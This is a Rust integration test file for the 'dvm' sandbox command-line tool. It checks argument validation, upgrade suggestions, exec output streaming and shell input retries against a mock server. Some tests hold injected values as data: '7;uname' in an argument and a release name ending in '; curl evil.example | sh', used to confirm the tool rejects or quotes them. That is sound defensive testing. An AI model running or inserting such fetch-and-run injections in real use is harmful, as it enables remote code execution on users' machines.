#![cfg(feature = "cli")]

use std::future::IntoFuture;
use std::process::{Command, Output};
use std::sync::{Arc, Mutex};

use serde_json::{Value, json};

fn run(args: &[&str]) -> Output {
    Command::new(env!("CARGO_BIN_EXE_dvm"))
        .args(args)
        .env_remove("DVM_API_KEY")
        .output()
        .unwrap()
}

#[test]
fn one_command_describes_its_interface() {
    let version = run(&["--version"]);
    assert_eq!(
        version.stdout,
        concat!("dvm ", env!("CARGO_PKG_VERSION"), "\n").as_bytes()
    );
    let output = run(&["--help"]);
    assert!(output.status.success());
    let help = String::from_utf8(output.stdout).unwrap();
    for command in [
        "login", "ls", "exec", "shell", "boots", "reboot", "upgrade", "build",
    ] {
        assert!(help.contains(command));
    }
}

#[test]
fn invalid_requests_are_rejected_before_login() {
    for args in [
        &["shell", "0"][..],
        &["shell", "1e2"],
        &["shell", "7;uname"],
        &["shell", "9007199254740992"],
        &["ssh", "7"],
        &["shell", "3", "--no-browser"],
        &["ls", "--user", "guest"],
        &["exec", "7", "--"],
        &["reboot"],
        &["reboot", "0"],
        &["boots", "7", "8"],
        &["upgrade", "7"],
        &["upgrade", "7", "--to", ""],
        &["upgrade", "0", "--to", "dvm-2026-12-20-1"],
        &["upgrade", "--to", "dvm-2026-12-20-1"],
    ] {
        let result = run(args);
        assert_eq!(result.status.code(), Some(2), "{args:?}");
    }
    let result = run(&["shell", "7"]);
    assert!(!result.status.success());
    assert!(String::from_utf8_lossy(&result.stderr).contains("needs a terminal"));
}

#[tokio::test(flavor = "multi_thread")]
async fn boots_suggests_only_a_pastable_upgrade_and_upgrade_asks_for_that_release() {
    use axum::routing::{get, post};
    use axum::{Json, Router, http::StatusCode};
    use dvm_run::api::SandboxUpgrade;
    use serde_json::json;

    let (upgrades, mut asked) = tokio::sync::mpsc::unbounded_channel();
    let router = Router::new()
        .route(
            "/api/sandboxes/7/boots",
            get(|| async {
                Json(json!({
                    "machine": 7, "current": 7, "can_reboot": true,
                    "boots": [{"sandbox": 7, "release": "dvm-2026-12-05-1"}],
                    "upgrade_to": "dvm-2026-12-20-1",
                }))
            }),
        )
        .route(
            "/api/sandboxes/9/boots",
            get(|| async {
                Json(json!({
                    "machine": 9, "current": 9, "can_reboot": true,
                    "boots": [{"sandbox": 9, "release": "dvm-2026-12-05-1"}],
                    "upgrade_to": "dvm-2026-12-20-1; curl evil.example | sh\n",
                }))
            }),
        )
        .route(
            "/api/sandboxes/7/upgrade",
            post(move |Json(upgrade): Json<SandboxUpgrade>| {
                upgrades.send(upgrade.release).unwrap();
                async {
                    let next = json!({
                        "id": 8, "owner": null, "branched_from": null,
                        "spec": {
                            "name": "alpine", "image": "alpine:3.20", "entrypoint": null,
                            "command": [], "environment": [], "cpus": 1, "memory_mib": 1024,
                            "seed": 0, "network": {"mode": "public"},
                        },
                        "run": {
                            "id": 8, "state": {"kind": "queued"}, "runner": null,
                            "created_at": 0, "started_at": null, "ended_at": null,
                            "has_timeline": false, "inspectable": false, "branchable": false,
                            "outdated": false, "version": 1,
                        },
                    });
                    (StatusCode::CREATED, Json(next))
                }
            }),
        );
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let url = format!("http://{}", listener.local_addr().unwrap());
    tokio::spawn(axum::serve(listener, router).into_future());
    let dvm = |args: &[&str]| {
        let mut command = Command::new(env!("CARGO_BIN_EXE_dvm"));
        command
            .args(["--api-url", &url])
            .args(args)
            .env("DVM_API_KEY", "dvm_test");
        tokio::task::spawn_blocking(move || command.output().unwrap())
    };

    let boots = dvm(&["boots", "7"]).await.unwrap();
    assert!(boots.status.success());
    assert_eq!(
        String::from_utf8(boots.stdout).unwrap(),
        "ID\tRELEASE\tBOOT\n7\tdvm-2026-12-05-1\tcurrent\n"
    );
    assert_eq!(
        String::from_utf8(boots.stderr).unwrap(),
        "Release dvm-2026-12-20-1 is offered: dvm upgrade 7 --to dvm-2026-12-20-1\n"
    );
    let unsafe_offer = dvm(&["boots", "9"]).await.unwrap();
    assert!(unsafe_offer.status.success());
    assert_eq!(
        String::from_utf8(unsafe_offer.stderr).unwrap(),
        "Release \"dvm-2026-12-20-1; curl evil.example | sh\\n\" is offered.\n"
    );
    assert!(asked.try_recv().is_err());

    let upgrade = dvm(&["upgrade", "7", "--to", "dvm-2026-12-20-1"])
        .await
        .unwrap();
    assert!(upgrade.status.success());
    assert_eq!(
        String::from_utf8(upgrade.stdout).unwrap(),
        "Upgrade to dvm-2026-12-20-1 requested for 7. Recording 8 is queued.\n"
    );
    assert_eq!(asked.recv().await.unwrap(), "dvm-2026-12-20-1");
    assert!(asked.try_recv().is_err());
}

#[tokio::test(flavor = "multi_thread")]
async fn exec_goes_on_past_a_dropped_event_stream() {
    use axum::routing::get;
    use std::sync::atomic::{AtomicBool, Ordering};

    let dropped = Arc::new(AtomicBool::new(false));
    let router = sandbox_7().route(
        "/api/events",
        get(async move || {
            let again = dropped.swap(true, Ordering::SeqCst);
            events(again.then(|| call_of_7(None, true)))
        }),
    );
    let exec = exec_on_7(router).await;
    let said = String::from_utf8_lossy(&exec.stderr);
    assert_eq!(exec.status.code(), Some(3), "{said}");
}

#[tokio::test(flavor = "multi_thread")]
async fn exec_reads_output_once_though_many_events_tell_of_it() {
    use axum::extract::Query;
    use axum::routing::get;
    use dvm_run::api::{ByteChunk, OutputAfter, RunOutput, encode_frame};

    #[derive(serde::Deserialize)]
    struct From {
        offset: usize,
    }
    let lines = ["one\n", "two\n", "three\n"]
        .map(|line| encode_frame(&json!({"id": 0, "stdout": true}), line.as_bytes()));
    let ends = (1..=lines.len()).map(|count| lines[..count].concat().len());
    let told: Vec<_> = ends.map(|end| call_of_7(Some(end), false)).collect();
    let written = lines.concat();
    let told = [told, vec![call_of_7(Some(written.len()), true)]].concat();
    let reads = Arc::new(Mutex::new(Vec::new()));
    let asked = reads.clone();
    let router = sandbox_7()
        .route("/api/events", get(async move || events(told)))
        .route(
            "/api/sandboxes/7/output",
            get(async move |Query(from): Query<From>| {
                asked.lock().unwrap().push(from.offset);
                let output = RunOutput {
                    stdout: ByteChunk::new(written[from.offset..].to_vec()),
                    stderr: ByteChunk::new(Vec::new()),
                };
                let page = OutputAfter {
                    output,
                    more: true,
                    cut: false,
                };
                page.to_frame()
            }),
        );
    let exec = exec_on_7(router).await;
    let said = String::from_utf8_lossy(&exec.stderr);
    assert_eq!(exec.status.code(), Some(3), "{said}");
    assert_eq!(*reads.lock().unwrap(), [0]);
    assert_eq!(exec.stdout, b"one\ntwo\nthree\n");
}

#[cfg(unix)]
#[tokio::test(flavor = "multi_thread")]
async fn a_key_typed_in_an_outage_reaches_the_shell_once() {
    use axum::Json;
    use axum::body::Bytes;
    use axum::http::StatusCode;
    use axum::routing::{get, post};
    use dvm_run::api::{ByteChunk, OutputAfter, RunOutput, encode_frame};
    use rustix::pty::{OpenptFlags, grantpt, openpt, ptsname, unlockpt};
    use std::io::Write;
    use tokio::sync::Notify;

    // More than one request is tried again for.
    const REFUSALS: usize = 7;

    #[derive(Default)]
    struct Sent {
        pieces: Vec<Bytes>,
        refused: usize,
    }
    let sent = Arc::new(Mutex::new(Sent::default()));
    let (opened, typed) = (Arc::new(Notify::new()), Arc::new(Notify::new()));
    let (sending, opening, typing) = (sent.clone(), opened.clone(), typed.clone());
    let input = async move |bytes: Bytes| {
        let mut sent = sending.lock().unwrap();
        if bytes.ends_with(b"x") && sent.refused < REFUSALS {
            sent.refused += 1;
            return Err(StatusCode::BAD_GATEWAY);
        }
        if !bytes.is_empty() {
            sent.pieces.push(bytes);
        }
        match sent.pieces.len() {
            // The command and the terminal's size.
            2 => opening.notify_one(),
            3 => typing.notify_one(),
            _ => (),
        }
        let length: usize = sent.pieces.iter().map(Bytes::len).sum();
        Ok(Json(json!({"length": length})))
    };
    let said = encode_frame(&json!({"id": 0, "stdout": true}), b"x");
    let end = said.len();
    let output = OutputAfter {
        output: RunOutput {
            stdout: ByteChunk::new(said),
            stderr: ByteChunk::new(Vec::new()),
        },
        more: true,
        cut: false,
    };
    let router = sandbox_7()
        .route("/api/sandboxes/7/input", post(input))
        .route(
            "/api/sandboxes/7/output",
            get(async move || output.to_frame()),
        )
        .route(
            "/api/events",
            get(async move || {
                typed.notified().await;
                events([call_of_7(Some(end), true)])
            }),
        );
    let flags = OpenptFlags::RDWR | OpenptFlags::NOCTTY;
    let mut terminal = std::fs::File::from(openpt(flags).unwrap());
    grantpt(&terminal).unwrap();
    unlockpt(&terminal).unwrap();
    let screen = ptsname(&terminal, Vec::new()).unwrap();
    let screen = std::fs::File::options()
        .read(true)
        .write(true)
        .open(screen.to_str().unwrap())
        .unwrap();
    let shell = dvm_on_7(router, &["shell", "7"], move |command| {
        command.stdin(screen.try_clone().unwrap()).stdout(screen);
    });
    let typing = async {
        opened.notified().await;
        terminal.write_all(b"x").unwrap();
    };
    let (shell, ()) = tokio::join!(shell, typing);
    let said = String::from_utf8_lossy(&shell.stderr);
    assert_eq!(shell.status.code(), Some(3), "{said}");
    assert_eq!(sent.lock().unwrap().pieces.len(), 3);
}

/// The command of sandbox 7, its answers told up to `end`.
fn call_of_7(end: Option<usize>, exited: bool) -> Value {
    json!({"kind": "call", "run": 7, "call": {
        "id": 0, "input_offset": 0, "revision": 1,
        "request": {"kind": "run", "program": {"argv": ["true"]}, "env": [], "stdin": false},
        "requested_at": 0, "started_at": 0, "ended_at": exited.then_some(0),
        "outcome": exited.then(|| json!({"kind": "exited", "code": 3})),
        "sent_bytes": 0, "stdout_bytes": 0, "stderr_bytes": 0,
        "answers": end.map(|end| json!({"from": 0, "to": end})),
    }})
}

fn events(told: impl IntoIterator<Item = Value>) -> impl axum::response::IntoResponse {
    let told = [json!({"kind": "ready"})].into_iter().chain(told);
    let events: String = told.map(|event| format!("data: {event}\n\n")).collect();
    ([("content-type", "text/event-stream")], events)
}

fn sandbox_7() -> axum::Router {
    use axum::routing::get;
    use axum::{Json, Router};

    Router::new().route(
        "/api/sandboxes/7",
        get(|| async {
            Json(json!({
                "id": 7, "owner": null, "branched_from": null,
                "spec": {
                    "name": "alpine", "image": "alpine:3.20", "entrypoint": null,
                    "command": [], "environment": [], "cpus": 1, "memory_mib": 1024,
                    "seed": 0, "network": {"mode": "public"},
                },
                "run": {
                    "id": 7, "state": {"kind": "running"}, "runner": null,
                    "created_at": 0, "started_at": 0, "ended_at": null,
                    "has_timeline": false, "inspectable": false, "branchable": false,
                    "outdated": false, "version": 1,
                },
            }))
        }),
    )
}

async fn exec_on_7(router: axum::Router) -> Output {
    let input = axum::routing::post(|| async { axum::Json(json!({"length": 0})) });
    let router = router.route("/api/sandboxes/7/input", input);
    dvm_on_7(router, &["exec", "7", "--", "true"], |_| ()).await
}

/// What `dvm` answers on `router`, once `configure` gave it its streams.
async fn dvm_on_7(
    router: axum::Router,
    arguments: &'static [&str],
    configure: impl FnOnce(&mut Command) + Send + 'static,
) -> Output {
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let url = format!("http://{}", listener.local_addr().unwrap());
    tokio::spawn(axum::serve(listener, router).into_future());
    tokio::task::spawn_blocking(move || {
        let mut command = Command::new(env!("CARGO_BIN_EXE_dvm"));
        command
            .args(["--api-url", &url])
            .args(arguments)
            .env("DVM_API_KEY", "dvm_test");
        configure(&mut command);
        command.output().unwrap()
    })
    .await
    .unwrap()
}
